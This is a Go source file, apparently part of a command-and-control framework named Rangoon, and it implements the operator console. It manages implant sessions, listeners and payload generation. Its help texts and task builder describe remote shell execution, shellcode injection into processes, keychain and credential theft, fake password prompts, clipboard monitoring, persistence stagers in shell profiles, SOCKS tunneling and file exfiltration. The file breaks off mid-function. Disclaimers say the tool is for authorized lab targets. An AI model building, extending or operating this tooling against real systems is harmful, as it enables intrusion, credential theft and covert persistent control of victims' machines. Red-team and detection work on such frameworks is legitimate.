package console

import (
	"bufio"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/peterh/liner"
	"golang.org/x/term"

	"rangoon/internal/generator"
	"rangoon/internal/operatorapi"
	"rangoon/internal/protocol"
	"rangoon/internal/transport"
)

const (
	maxInline           = 2000    // chars of task output shown inline
	maxConsoleWASMBytes = 8 << 20 // keep operator-side file handling aligned with implant limit
)

// Run starts the interactive operator console (blocks).
func Run(srv OperatorService, addr string) {
	var mu sync.Mutex // guards stdout ordering AND the current-session var
	current := ""     // session currently interacted with
	pendingOps := make(map[string]string)

	// promptTextLocked returns the prompt for the current state; empty
	// string means "task in flight - show no prompt". Caller holds mu.
	promptTextLocked := func() string {
		if current == "" {
			return "rangoon> "
		}
		if sess := srv.Get(current); sess != nil && srv.Outstanding(sess.ID) > 0 {
			return ""
		}
		return fmt.Sprintf("agent(%s)> ", current)
	}

	// full task output is appended to logs/<session>.log - console display
	// truncates long output, the log never does
	logDir := "logs"
	_ = os.MkdirAll(logDir, 0o755)
	logPath := func(sid string) string { return filepath.Join(logDir, sid+".log") }

	// OnTaskSent/OnResult update TaskLog state; the console only prints
	// at submission ("running") and completion ("completed"/"failed").
	srv.AddResultHandler(func(r operatorapi.ResultEvent) {
		mu.Lock()
		defer mu.Unlock()

		if f, err := os.OpenFile(logPath(r.SessionID),
			os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644); err == nil {
			fmt.Fprintf(f, "=== %s %s ===\n%s\n\n", time.Now().Format("15:04:05"), r.TaskID, r.Data)
			f.Close()
		}

		opKey := r.SessionID + ":" + r.TaskID
		op, ok := pendingOps[opKey]
		if ok {
			delete(pendingOps, opKey)
		}
		if ok && strings.HasPrefix(op, "download:") {
			local := strings.TrimPrefix(op, "download:")
			if r.Error != "" {
				fmt.Printf("\n[%s] %s failed: %s\n", r.SessionID, r.TaskID, r.Error)
			} else {
				data, err := base64.StdEncoding.DecodeString(r.Data)
				if err == nil {
					if mkErr := os.MkdirAll(filepath.Dir(local), 0o755); mkErr == nil {
						err = os.WriteFile(local, data, 0o644)
					}
				}
				if err != nil {
					fmt.Printf("\n[%s] %s failed: save failed: %v\n", r.SessionID, r.TaskID, err)
				} else {
					fmt.Printf("\n[%s] %s completed (saved %d bytes -> %s)\n", r.SessionID, r.TaskID, len(data), local)
				}
			}
		} else if r.Error != "" {
			fmt.Printf("\n[%s] %s failed: %s\n", r.SessionID, r.TaskID, r.Error)
		} else {
			out := r.Data
			if len(out) > maxInline {
				out = out[:maxInline] + fmt.Sprintf("\n... (%d bytes total, truncated - full output: %s)",
					len(r.Data), logPath(r.SessionID))
			}
			// output first, completion footer after (CS/Mythic style)
			fmt.Printf("\n%s\n[%s] %s completed\n", out, r.SessionID, r.TaskID)
		}

		// redraw the prompt once no task is in flight for the
		// interacted session (or at the top level)
		if pt := promptTextLocked(); pt != "" {
			fmt.Print(pt)
		}
	})

	fmt.Printf("Rangoon server console - https://%s\n", addr)
	fmt.Printf("PSK: %s\n", srv.PSK())
	fmt.Println("Type 'help' for commands.")

	if term.IsTerminal(int(os.Stdin.Fd())) {
		// interactive: real readline with history (arrow keys, Ctrl-R)
		lr := liner.NewLiner()
		defer lr.Close()

		histFile := filepath.Join(os.Getenv("HOME"), ".rangoon_history")
		if f, err := os.Open(histFile); err == nil {
			lr.ReadHistory(f)
			f.Close()
		}
		defer func() {
			if f, err := os.Create(histFile); err == nil {
				lr.WriteHistory(f)
				f.Close()
			}
		}()

		for {
			mu.Lock()
			pt := promptTextLocked()
			mu.Unlock()

			line, err := lr.Prompt(pt)
			if err == liner.ErrPromptAborted { // Ctrl-C
				continue
			}
			if err != nil { // EOF (Ctrl-D)
				fmt.Println()
				return
			}
			line = strings.TrimSpace(line)
			if line != "" {
				lr.AppendHistory(line)
				handleLine(srv, &current, line, addr, &mu, pendingOps)
			}
		}
	}

	// non-interactive (piped stdin, scripted tests): plain scanner
	scanner := bufio.NewScanner(os.Stdin)
	scanner.Buffer(make([]byte, 1024*1024), 1024*1024) // large lines (upload)

	fmt.Print("rangoon> ")
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" {
			handleLine(srv, &current, line, addr, &mu, pendingOps)
		}
		mu.Lock()
		if pt := promptTextLocked(); pt != "" {
			fmt.Print(pt)
		}
		mu.Unlock()
	}
}

func printHelp(args []string) {
	if len(args) == 0 {
		fmt.Println(generalHelpText)
		return
	}
	topic := strings.ToLower(strings.TrimSpace(args[0]))
	if topic == "" {
		fmt.Println(generalHelpText)
		return
	}
	switch topic {
	case "listener", "listeners", "transport", "transports":
		fmt.Println(listenerHelpText())
	case "generate", "generator", "payload":
		fmt.Println(generateHelpText())
	case "sessions", "session", "interact":
		fmt.Println(sessionHelpText)
	case "tasks", "task", "jobs", "jobkill":
		fmt.Println(taskHelpText)
	case "files", "file", "fs", "ls", "find", "read", "write", "rm", "download", "upload", "get", "screenshot":
		fmt.Println(fileHelpText)
	case "network", "net", "socks", "rportfwd", "link_tcp", "sshexec", "portscan", "netstat", "interfaces", "routes":
		fmt.Println(networkHelpText)
	case "system", "host", "info", "sysinfo", "ps", "processes", "env", "pwd", "disk_usage", "service_status", "defenses":
		fmt.Println(systemHelpText)
	case "wasm", "wasi":
		fmt.Println(wasmHelpText)
	case "native", "bof", "macho", "mach-o", "dylib":
		fmt.Println(nativeHelpText)
	case "object":
		fmt.Println(objectRemovedHelpText)
	case "exec", "execute":
		fmt.Println(execHelpText)
	case "operator", "server", "client", "clients", "psk", "autorun", "history", "export", "note", "tags", "exit", "quit":
		fmt.Println(operatorHelpText)
	case "agent", "control", "sleep", "rspawnto", "rspawn", "rinject", "kill", "persist":
		fmt.Println(agentControlHelpText)
	case "creds", "credentials":
		fmt.Println(credentialsHelpText)
	case "both", "common", "universal", "shared":
		fmt.Println(commonHelpText)
	case "macos", "darwin", "masos", "postex":
		fmt.Println(renderModules("darwin"))
	case "linux":
		fmt.Println(renderModules("linux"))
	case "module", "modules", "registry", "inventory":
		fmt.Println(renderModuleInventory())
	default:
		// per-module help: `help tcc`, `help jxa`, ...
		if text, ok := moduleHelp(topic); ok {
			fmt.Println(text)
			return
		}
		fmt.Printf("no help topic for %q\n", topic)
		fmt.Println("try: help")
	}
}

const generalHelpText = `Help

Command              Description                                  Usage
sessions             list sessions                                 sessions
interact             select a session                              interact <id|index>
tasks                show task history                             tasks
jobs                 show queued/running jobs                      jobs
back                 return to server prompt                       back
note                 annotate current session                      note <text>
tags                 set session tags                              tags <tag1,tag2>

listeners            list beacon listeners                         listeners
listener add         create named listener                         listener add <name> --bind=<addr> --url=<url>
listener stop        stop named listener                           listener stop <name>
generate             build/export payload                          generate --listener=<name> --os=<os> --arch=<arch>
clients              list operator API clients                     clients
history              show persisted session history                history [filter]
export               export session history                        export <session-id>
psk                  show server PSK                               psk
exit / quit          quit console/UI session                       exit

cd                   change remote working directory               cd <path>
pwd                  show remote working directory                 pwd
ls                   list remote directory                         ls [path]
find                 search remote filenames                       find <path> [glob]
read                 read remote file as base64                    read <path>
write                write base64 data to remote file              write <remote> <b64data>
rm                   remove remote file or directory               rm <path>
download             download remote file to operator              download <remote> [local]
upload               upload local file to remote host              upload <local> <remote>
get                  remote host downloads URL to file             get <url> <remote-path>

info / sysinfo       host, user, OS, process metadata              info
whoami               show current user and privilege              whoami
ps / processes       process list                                  ps
env                  environment variables                         env
disk_usage           filesystem usage                              disk_usage
service_status       service status using system tools             service_status <name>
defenses             visible security tooling inventory            defenses

exec                 run existing program on Beacon host           exec <prog> [args...]
shell                run command through /bin/sh -c                shell <cmdline>
wasm                 run local WASM file in sandbox                wasm <file.wasm> [args...]
bof                  run local BOF .o file                         bof <file.o> [args...]
sleep                change beacon interval                        sleep <sec> [jitter 0-100%]
rspawnto             show or set the spawn target                    rspawnto [/bin/sleep 9000]
rspawn               spawn target + inject agent into it            rspawn
rinject              inject shellcode into an existing process      rinject <pid> <file | hex:>
kill                 task the agent to exit                        kill

netstat              network connections                           netstat
interfaces           network interface inventory                   interfaces
routes               route table                                   routes
portscan             TCP connect scan                              portscan <host> <ports...>
socks                SOCKS5 tunnel through current session         socks [port] / socks stop
rportfwd             reverse port forward                          rportfwd <port> <host> <dport>
link_tcp             parent TCP link listener for child payloads   link_tcp <port> / link_tcp stop <port>
sshexec              run command over SSH with private key         sshexec <host[:port]> <user> <key-path> <cmd...>

creds                credential inventory                          creds

Imported files

Command              Description                                  Usage
wasm                 run local WASM directly                       wasm <local-file.wasm> [args...]
bof                  run local .o directly                         bof <local-file.o> [args...]

macOS

Command              Description                                  Usage
jxa                  JavaScript for Automation                     jxa <script>
osa                  AppleScript                                   osa <script>
askpass              native password dialog                        askpass [text]
tcc                  TCC permission enumeration                    tcc
spotlight            whole-disk content search                     spotlight <query>
ps_net               socket-to-process mapping                     ps_net
screenshot           screen capture                                screenshot
browser_history      browser history inventory                     browser_history [base-dir]
wifi                 network services and SSIDs                    wifi [passwords]
privesc              escalation checklist                          privesc
keychain             keychain item inventory                       keychain
keychain_find        read one keychain item                        keychain_find <service>
clipboard            current pasteboard contents                   clipboard
clipboard_watch      watch pasteboard changes                      clipboard_watch [secs]
hostsweep            subnet host discovery                         hostsweep <base-prefix|cidr>
persist_shellrc      append stager to shell profiles               persist_shellrc <cmd>
persist_list         inventory persistence locations               persist_list`

const commonHelpText = generalHelpText

func listenerHelpText() string {
	return fmt.Sprintf(`Listener commands

Usage:
  listeners
      List configured listener jobs.

  listener add <name> [--type=TYPE] --bind=ADDR --url=PUBLIC_URL
      Start a named listener.

  listener stop <name>
      Stop a named listener.

Available transport methods:
  %-18s TCP/TLS HTTPS POST; default path %s
  %-18s TCP/TLS HTTPS POST with required lab agent client certificate
  %-18s TCP/TLS WebSocket; default path %s
  %-18s UDP/QUIC/TLS stream transport
  %-18s TCP length-prefixed envelope transport

Examples:
  listener add lab-https --type=%s --bind=0.0.0.0:8443 --url=https://192.168.0.204:8443
  listener add lab-mtls  --type=%s --bind=0.0.0.0:8444 --url=https://192.168.0.204:8444
  listener add lab-ws    --type=%s --bind=0.0.0.0:8445 --url=wss://192.168.0.204:8445
  listener add lab-quic  --type=%s --bind=0.0.0.0:8446 --url=quic://192.168.0.204:8446
  listener add lab-tcp   --type=%s --bind=0.0.0.0:8447 --url=tcp://192.168.0.204:8447

Notes:
  --bind is where the server listens. 0.0.0.0 means all local interfaces.
  --url is what generated agents use to connect. Do not use 0.0.0.0 in --url.
  If --type is omitted, Rangoon uses %s.

Paths (appended automatically - you normally never type them):
  --url without a path gets the transport's default:
    %s / %s -> %s
    %s                    -> %s
    %s                    -> (no path; QUIC has no URL path)
    %s                    -> (no path; raw TCP has no URL path)
  Custom paths are for masquerading as a real web app - any path you
  choose works as long as it starts with /. Custom paths apply only to
  HTTPS and WebSocket listeners.

Custom path examples (these are CUSTOM paths, not the defaults):
  listener add api --type=%s --bind=0.0.0.0:8447 --url=https://192.168.0.204:8447/cdn/assets/v9/config.json
  listener add ws  --type=%s --bind=0.0.0.0:8448 --url=wss://192.168.0.204:8448/chat/session/socket`,
		// transport table
		transport.TypeHTTPSBeacon, transport.DefaultHTTPSAgentPath,
		transport.TypeHTTPSMTLSBeacon,
		transport.TypeWebSocketTLS, transport.DefaultWebSocketAgentPath,
		transport.TypeQUIC,
		transport.TypeTCPBeacon,
		// examples
		transport.TypeHTTPSBeacon,
		transport.TypeHTTPSMTLSBeacon,
		transport.TypeWebSocketTLS,
		transport.TypeQUIC,
		transport.TypeTCPBeacon,
		// notes: default type (1)
		transport.TypeHTTPSBeacon,
		// paths section
		transport.TypeHTTPSBeacon,
		transport.TypeHTTPSMTLSBeacon,
		transport.DefaultHTTPSAgentPath,
		transport.TypeWebSocketTLS,
		transport.DefaultWebSocketAgentPath,
		transport.TypeQUIC,
		transport.TypeTCPBeacon,
		// custom path examples
		transport.TypeHTTPSBeacon,
		transport.TypeWebSocketTLS,
	)
}

func generateHelpText() string {
	return fmt.Sprintf(`Generate command

Usage:
  generate [--listener=NAME] [--type=TYPE] [--os=OS] [--arch=ARCH] [--sleep=SECONDS] [--jitter=0-100%%] [--url=URL] [--out=DIR] [--name=FILE]

Common examples:
  generate --listener=lab-https --os=linux --arch=arm64
  generate --listener=lab-mtls --os=darwin --arch=arm64 --sleep=30 --jitter=20
  generate --type=%s --url=https://192.168.0.204:8443 --os=linux --arch=amd64

Options:
  --listener=NAME   Use the selected listener's type, bind address, and public URL.
  --type=TYPE       Transport type when not using --listener.
  --os=OS           Target GOOS, for example linux or darwin.
  --arch=ARCH       Target GOARCH, for example amd64 or arm64.
  --sleep=SECONDS   Beacon sleep interval.
  --jitter=0-100%%   Randomize sleep by this percentage.
  --url=URL         Explicit server/listener URL.
  --out=DIR         Output directory.
  --name=FILE       Output filename. Default: rangoon-<os>-<arch>.

Available transport methods:
  %s
  %s
  %s
  %s
  %s

Behavior:
  Generated payloads are native executables: Mach-O for macOS and ELF for Linux.
  Linux-hosted macOS native builds use RANGOON_OSXCROSS_ROOT or RANGOON_DARWIN_CC/RANGOON_DARWIN_CXX when a Darwin cross-toolchain is installed.
  Set RANGOON_ALLOW_DARWIN_NO_CGO=1 only for a basic macOS payload without BOF/Mach-O/dylib/wasm/rinject runners.
  New HTTP/WebSocket payload URLs include protocol=%s and agent_version=%s.
  QUIC and TCP payload URLs do not use HTTP query parameters.
  mTLS payloads embed the lab client certificate material automatically when generated from an mTLS listener.`,
		transport.TypeHTTPSBeacon,
		transport.TypeHTTPSBeacon,
		transport.TypeHTTPSMTLSBeacon,
		transport.TypeWebSocketTLS,
		transport.TypeQUIC,
		transport.TypeTCPBeacon,
		protocol.TransportProtocolVersion,
		protocol.AgentVersion,
	)
}

const sessionHelpText = `Session commands

Usage:
  sessions
      List live sessions.

  interact <id|index>
      Select a session by full ID, ID prefix, or visible list index.

  back
      Return to the top-level rangoon prompt.

  history [filter]
      Show persisted session history.

  note <text>
      Set a note on the current session.

  tags <tag...>
      Set tags on the current session.`

const taskHelpText = `Task and job commands

Usage:
  tasks
      Show task history for the current session.

  jobs
      Show queued/running jobs across all live sessions.

  jobkill <task-id>
      Cancel a queued task before it is delivered to the agent. Sent/running
      tasks cannot be cancelled by the server.

  sleep <sec> [jitter 0-100%]
      Change the selected agent's beacon interval.

Task lifecycle:
  queued -> running -> completed
  queued/running -> failed
  queued -> expired when TTL passes before delivery`

const fileHelpText = `File and filesystem commands

Most file commands require an active session. Use interact <id|index> first.

Usage:
  ls [path]
      List a directory on the selected test host. Defaults to current directory.

  find <path> [glob]
      Search for file names under a path. Example glob: *.conf

  read <path>
      Read a remote file and return base64 data inline.

  write <remote> <b64data>
      Write base64-decoded data to a remote path.

  download <remote> [local]
      Read a remote file and save it under ./downloads/ or the provided local path.

  upload <local> <remote>
      Read a local file and write it to the selected test host.

  get <url> <remote-path>
      Ask the selected test host to download a URL to a remote path.

  rm <path>
      Remove a remote file or directory.

  screenshot
      Capture a screen image on supported lab targets and save it under ./downloads/.`

const networkHelpText = `Network commands

Most network commands require an active session. Use interact <id|index> first.

Usage:
  netstat
      Show network connection inventory from the selected test host.

  interfaces
      Show network interface inventory.

  routes
      Show routing table information.

  portscan <host> <ports...>
      TCP connect scan from the selected test host.
      Example: portscan 192.168.0.1 22,80 443 1000-1100

  socks [port]
      Start a local SOCKS5 listener tunneled through the selected session.
      Default port: 1080

  socks stop
      Stop the local SOCKS5 listener.

  rportfwd <bind-port> <dest-host> <dest-port>
      Bind a port on the selected test host and forward accepted connections to a destination.

  rportfwd stop <port>
      Stop a remote port forward by bind port.

  link_tcp <port>
      Start a TCP link listener on the selected session. Generate a child
      payload with tcp-beacon and point its URL at this host and port.

  link_tcp <bind-host> <port>
      Same as above, but bind only to a specific interface on the selected host.

  link_tcp stop <port>
      Stop a TCP link listener on the selected session.

  sshexec <host[:port]> <user> <key-path> <command...>
      Run a command over SSH using a local private key.`

const systemHelpText = `System inventory commands

Most system commands require an active session. Use interact <id|index> first.

Usage:
  info
  sysinfo
      Show host, user, OS, process, and working-directory metadata.

  ps
  processes
      Show process inventory.

  env
      Show environment variables.

  whoami
      Show the current effective username, UID/GID, groups, and privilege label.

  pwd
      Show current working directory.

  cd <path>
      Change current working directory for later tasks.

  disk_usage
      Show filesystem usage.

  service_status <name>
      Show service status using available system tooling on the selected test host.

  defenses
      Inventory visible security tooling on the selected authorized lab target.`

const wasmHelpText = `WASM module command

Usage:
  wasm <local-file.wasm> [args...]
      Load a local WASI module from the operator machine, send it as a task,
      and run it inside the agent's sandboxed wazero runtime.

Sandbox:
  - no filesystem preopens
  - no network host imports
  - no inherited process environment
  - 8 MiB module size limit
  - 16 MiB WASM memory limit
  - 1 MiB captured stdout/stderr limit
  - 10 second timeout

Example module:
  GOOS=wasip1 GOARCH=wasm go build -o hello.wasm ./examples/wasm/hello
  wasm ./hello.wasm one two`

const nativeHelpText = `Native module commands

Command              Description                                  Usage
bof                  run local BOF .o file                         bof <local-file.o> [args...]
macho                run local Mach-O executable                   macho <local-file> [args...]
dylib                load local dylib                              dylib <local-file.dylib>

BOF works for both macOS and Linux:
- macOS Beacon: Mach-O .o
- Linux Beacon: ELF .o
- architecture must match: arm64 with arm64, amd64 with amd64`

const objectRemovedHelpText = `The object command was removed.

Use this instead:
bof <local-file.o> [args...]`

const execHelpText = `Remote process execution command

Command              Description                                  Usage
exec                 run existing program on Beacon host           exec <prog> [args...]

Examples:
exec /bin/hostname
exec /usr/bin/id
exec /bin/ls /tmp

For local operator-side files, use bof, macho, dylib, or wasm.`

const operatorHelpText = `Operator/server commands

Usage:
  psk
      Show the server PSK used by generated lab agents.

  clients
      Show remote operator clients connected to the operator API.

  modules
      List platform modules for the selected session OS.
      Use help modules for the full table inventory.

  autorun
      Show configured autorun tasks.

  autorun <task...>
      Set tasks to enqueue automatically for each new session.

  autorun clear
      Clear autorun tasks.

  history [filter]
      Show persisted session history.

  export <id>
      Write a session export JSON file to ./exports/.

  note <text>
      Set a note on the current session.

  tags <tag...>
      Set tags on the current session.

  exit
  quit
      Quit the console.`

const agentControlHelpText = `Agent control commands

These commands require an active session. Use interact <id|index> first.

Usage:
  sleep <sec> [jitter 0-100%]
      Change the selected lab agent's beacon interval.

rspawnto [show]
      Show the configured sacrificial-process command.

  rspawnto <path> [args...]
      Set the sacrificial-process command (e.g. rspawnto /bin/sleep 9000).

  rspawn
      Spawn the configured rspawnto target and inject the agent into it.

  rinject <pid> <file | hex:<bytes>>
      Inject raw shellcode into an existing process. The file is read on
      the target (upload it first, or pass a hex: literal for tiny tests).
      Shellcode arch must match the target process; build it with
      msfvenom or the shellcode/ kit. Use only on authorized lab targets.

  kill
      Task the selected lab agent to exit.

  persist [name] [remove]
      Install or remove user-level persistence on an authorized lab target.
      Use only in disposable test environments where this behavior is expected.`

const credentialsHelpText = `Credential inventory command

Usage:
  creds
      Run credential inventory on the selected authorized lab target.

Notes:
  Use only on systems where you have explicit authorization.
  Treat output as sensitive. Avoid pasting results into shared tickets or logs.
  Prefer disposable lab VMs and rotate/revoke any real credentials exposed during testing.`

func handleLine(srv OperatorService, current *string, line, addr string, mu *sync.Mutex, pendingOps map[string]string) {
	fields := strings.Fields(line)
	cmd, args := fields[0], fields[1:]

	switch cmd {
	case "help":
		printHelp(args)

	case "sessions":
		fmt.Printf("%-4s %-18s %-16s %-12s %-6s %-12s %-8s %s\n",
			"#", "SESSION", "HOST", "USER", "VER", "OS/ARCH", "PID", "LAST SEEN")
		for i, sess := range srv.Sessions() {
			if sess.Meta == nil {
				fmt.Printf("%-4d %-18s (handshaking)\n", i+1, sess.ID)
				continue
			}
			m := sess.Meta
			ver := m.Version
			if ver == "" {
				ver = "?"
			}
			fmt.Printf("%-4d %-18s %-16s %-12s %-6s %-12s %-8s %s\n",
				i+1, sess.ID, m.Hostname, m.Username, ver,
				m.OS+"/"+m.Arch, m.PID,
				time.Since(sess.LastSeen).Round(time.Second))
			if m.Version != protocol.AgentVersion {
				fmt.Printf("     ^ stale agent: v%s (server expects v%s) - regenerate & redeploy\n",
					ver, protocol.AgentVersion)
			}
		}

	case "interact":
		if len(args) != 1 {
			fmt.Println("usage: interact <id|index>")
			break
		}
		sess := srv.Get(args[0])
		if sess == nil {
			fmt.Println("no such session")
			break
		}
		mu.Lock()
		*current = sess.ID
		mu.Unlock()
		fmt.Printf("interacting with %s\n", sess.ID)

	case "back":
		mu.Lock()
		*current = ""
		mu.Unlock()

	case "psk":
		fmt.Println(srv.PSK())

	case "jobs":
		any := false
		for _, sess := range srv.Sessions() {
			for _, ti := range srv.TaskLog(sess.ID) {
				if ti.State == operatorapi.TaskRunning || ti.State == operatorapi.TaskSent || ti.State == operatorapi.TaskQueued {
					any = true
					age := time.Since(ti.SentAt)
					if ti.SentAt.IsZero() {
						age = time.Since(ti.QueuedAt)
					}
					fmt.Printf("%-18s %-6s %-8s %-12s %s\n",
						sess.ID, ti.ID, ti.State, age.Round(time.Second), ti.Cmd)
				}
			}
		}
		if !any {
			fmt.Println("no queued or running jobs")
		}

	case "listeners":
		printListeners(srv.Listeners())

	case "listener":
		handleListener(srv, args)

	case "socks":
		if len(args) > 0 && args[0] == "stop" {
			if srv.StopSocks() {
				fmt.Println("socks listener stopped")
			} else {
				fmt.Println("socks listener not running")
			}
			break
		}
		if *current == "" {
			fmt.Println("socks: interact with a session first")
			break
		}
		port := 1080
		if len(args) > 0 {
			if p, err := strconv.Atoi(args[0]); err == nil {
				port = p
			}
		}
		addr, err := srv.StartSocks(*current, port)
		if err != nil {
			fmt.Println("socks:", err)
			break
		}
		fmt.Printf("socks5 listening on %s (tunneled via session %s)\n", addr, *current)
		fmt.Println("use: proxychains, or curl --socks5-hostname " + addr + " ...")

	case "autorun":
		if len(args) == 0 {
			list := srv.Autorun()
			if len(list) == 0 {
				fmt.Println("autorun: (empty) - usage: autorun <task...> [task...] | autorun clear")
			} else {
				fmt.Println("autorun:", strings.Join(list, ", "))
			}
			break
		}
		if args[0] == "clear" {
			srv.SetAutorun(nil)
			fmt.Println("autorun cleared")
			break
		}
		srv.SetAutorun(args)
		fmt.Println("autorun set:", strings.Join(args, ", "))

	case "generate":
		doGenerate(srv, args, addr)

	case "history":
		filter := strings.ToLower(strings.Join(args, " "))
		fmt.Printf("%-18s %-5s %-16s %-12s %-12s %-20s %s\n",
			"SESSION", "LIVE", "HOST", "USER", "OS/ARCH", "TAGS", "NOTE")
		for _, sess := range srv.History() {
			hay := strings.ToLower(sess.ID + " " + sess.Note + " " + strings.Join(sess.Tags, " "))
			if sess.Meta != nil {
				hay += strings.ToLower(" " + sess.Meta.Hostname + " " + sess.Meta.Username + " " + sess.Meta.OS + "/" + sess.Meta.Arch)
			}
			if filter != "" && !strings.Contains(hay, filter) {
				continue
			}
			host, user, osArch := "", "", ""
			if sess.Meta != nil {
				host = sess.Meta.Hostname
				user = sess.Meta.Username
				osArch = sess.Meta.OS + "/" + sess.Meta.Arch
			}
			fmt.Printf("%-18s %-5t %-16s %-12s %-12s %-20s %s\n",
				sess.ID, sess.Live, host, user, osArch, strings.Join(sess.Tags, ","), sess.Note)
		}

	case "export":
		if len(args) != 1 {
			fmt.Println("usage: export <id>")
			break
		}
		exp, err := srv.ExportSession(args[0])
		if err != nil {
			fmt.Println("export failed:", err)
			break
		}
		if err := os.MkdirAll("exports", 0o755); err != nil {
			fmt.Println("export failed:", err)
			break
		}
		path := filepath.Join("exports", exp.Session.ID+".json")
		b, err := json.MarshalIndent(exp, "", "  ")
		if err == nil {
			err = os.WriteFile(path, b, 0o600)
		}
		if err != nil {
			fmt.Println("export failed:", err)
			break
		}
		fmt.Println("exported", path)

	case "clients":
		clients := srv.OperatorClients()
		if len(clients) == 0 {
			fmt.Println("no remote operator clients reported")
			break
		}
		fmt.Printf("%-16s %-6s %-22s %-7s %-7s %-12s %s\n", "NAME", "ACTIVE", "REMOTE", "STREAM", "REQS", "LAST SEEN", "LAST ENDPOINT")
		for _, client := range clients {
			fmt.Printf("%-16s %-6t %-22s %-7t %-7d %-12s %s\n",
				emptyDash(client.Name),
				client.Active,
				client.RemoteAddr,
				client.EventStream,
				client.Requests,
				time.Since(client.LastSeen).Round(time.Second),
				client.LastEndpoint)
		}

	case "modules":
		// filtered to the interacted session's OS; full listing otherwise
		osFilter := ""
		if *current != "" {
			if sess := srv.Get(*current); sess != nil && sess.Meta != nil && sess.Meta.OS != "" {
				osFilter = sess.Meta.OS
			}
		}
		fmt.Print(renderModules(osFilter))

	case "exit", "quit":
		os.Exit(0)

	default:
		sess := srv.Get(*current)
		if sess == nil {
			fmt.Printf("unknown command %q (no session selected?) - try 'help'\n", cmd)
			break
		}
		if cmd == "tasks" {
			fmt.Printf("%-6s %-8s %-12s %-12s %s\n", "ID", "STATE", "QUEUED", "AGE", "CMD")
			for _, ti := range srv.TaskLog(sess.ID) {
				age := time.Since(ti.DoneAt)
				if ti.DoneAt.IsZero() {
					age = time.Since(ti.QueuedAt)
				}
				fmt.Printf("%-6s %-8s %-12s %-12s %s\n",
					ti.ID, ti.State, ti.QueuedAt.Format("15:04:05"),
					age.Round(time.Second), ti.Cmd)
			}
			break
		}
		if cmd == "jobs" {
			any := false
			fmt.Printf("%-6s %-8s %-12s %s\n", "ID", "STATE", "AGE", "CMD")
			for _, ti := range srv.TaskLog(sess.ID) {
				if ti.State != operatorapi.TaskQueued && ti.State != operatorapi.TaskSent && ti.State != operatorapi.TaskRunning {
					continue
				}
				any = true
				age := time.Since(ti.SentAt)
				if ti.SentAt.IsZero() {
					age = time.Since(ti.QueuedAt)
				}
				fmt.Printf("%-6s %-8s %-12s %s\n", ti.ID, ti.State, age.Round(time.Second), ti.Cmd)
			}
			if !any {
				fmt.Println("no queued or running jobs")
			}
			break
		}
		if cmd == "jobkill" {
			if len(args) != 1 {
				fmt.Println("usage: jobkill <task-id>")
				break
			}
			if err := srv.CancelTask(sess.ID, args[0]); err != nil {
				fmt.Println("jobkill failed:", err)
			} else {
				fmt.Println("cancelled", args[0])
			}
			break
		}
		if cmd == "note" {
			if err := srv.SetSessionNote(sess.ID, strings.Join(args, " ")); err != nil {
				fmt.Println("note failed:", err)
			} else {
				fmt.Println("note updated")
			}
			break
		}
		if cmd == "tags" {
			if err := srv.SetSessionTags(sess.ID, args); err != nil {
				fmt.Println("tags failed:", err)
			} else {
				fmt.Println("tags updated")
			}
			break
		}
		taskCmd, taskArgs, ok := buildTask(srv, sess, cmd, args, pendingOps)
		if !ok {
			break
		}
		id, err := srv.Enqueue(sess.ID, taskCmd, taskArgs)
		if err != nil {
			fmt.Println("enqueue failed:", err)
			break
		}
		fmt.Printf("[%s] %s : running\n", sess.ID, id)
	}
}

// buildTask maps a console command to an implant task, handling the
// console-side work for upload/download.
func buildTask(srv OperatorService, sess *operatorapi.Session, cmd string, args []string, pendingOps map[string]string) (string, []string, bool) {
	switch cmd {
	case "info", "sysinfo", "ps", "processes", "env", "pwd", "netstat", "interfaces", "routes", "disk_usage", "creds", "defenses",
		"tcc", "keychain", "clipboard", "privesc", "ps_net", "persist_list":
		return cmd, nil, true
	case "rspawnto":
		// CS-style: no args shows the setting; args set it.
		if len(args) == 1 && args[0] == "show" {
			return cmd, nil, true
		}
		return cmd, args, true
	case "rinject":
		if len(args) != 2 {
			fmt.Println("usage: rinject <pid> <file | hex:<bytes>>")
			return "", nil, false
		}
		if p, err := strconv.Atoi(args[0]); err != nil || p <= 0 {
			fmt.Printf("rinject: invalid pid %q\n", args[0])
			return "", nil, false
		}
		return cmd, args, true
	case "rspawn":
		if len(args) != 0 {
			fmt.Println("usage: rspawn")
			return "", nil, false
		}
		return cmd, nil, true
	case "service_status":
		if len(args) != 1 {
			fmt.Println("usage: service_status <name>")
			return "", nil, false
		}
		return cmd, args, true
	case "find":
		root := "."
		if len(args) > 0 {
			root = args[0]
		}
		pattern := ""
		if len(args) > 1 {
			pattern = args[1]
		}
		return cmd, []string{root, pattern}, true
	case "portscan":
		if len(args) < 2 {
			fmt.Println("usage: portscan <host> <ports...>   (e.g. 22,80 443 1000-1100)")
			return "", nil, false
		}
		return cmd, args, true
	case "get":
		if len(args) != 2 {
			fmt.Println("usage: get <url> <remote-path>")
			return "", nil, false
		}
		return cmd, args, true
	case "jxa", "osa":
		if len(args) == 0 {
			fmt.Printf("usage: %s <script>\n", cmd)
			return "", nil, false
		}
		script := strings.Join(args, " ")
		// tolerate shell-style quoting: strip one matching outer pair
		if len(script) >= 2 {
			first, last := script[0], script[len(script)-1]
			if (first == '\'' && last == '\'') || (first == '"' && last == '"') {
				script = script[1 : len(script)-1]
			}
		}
		return cmd, []string{script}, true
	case "keychain_find":
		if len(args) == 0 {
			fmt.Println("usage: keychain_find <service>")
			return "", nil, false
		}
		return cmd, args, true
	case "clipboard_watch", "persist_shellrc", "askpass", "browser_history", "wifi":
		return cmd, args, true
	case "spotlight":
		if len(args) == 0 {
			fmt.Println("usage: spotlight <query>")
			return "", nil, false
		}
		return cmd, args, true
	case "bof":
		if len(args) == 0 {
			fmt.Println("usage: bof <local-file.o> [args-string]")
			fmt.Println("build with: clang -c -fno-pic -o file.o file.c")
			return "", nil, false
		}
		obj, rerr := os.ReadFile(args[0])
		if rerr != nil {
			fmt.Println("bof: local read failed:", rerr)
			return "", nil, false
		}
		argB64 := ""
		if len(args) > 1 {
			argB64 = base64.StdEncoding.EncodeToString([]byte(strings.Join(args[1:], " ")))
		}
		return cmd, []string{base64.StdEncoding.EncodeToString(obj), argB64}, true
	case "wasm":
		if len(args) == 0 {
			fmt.Println("usage: wasm <local-file.wasm> [args...]")
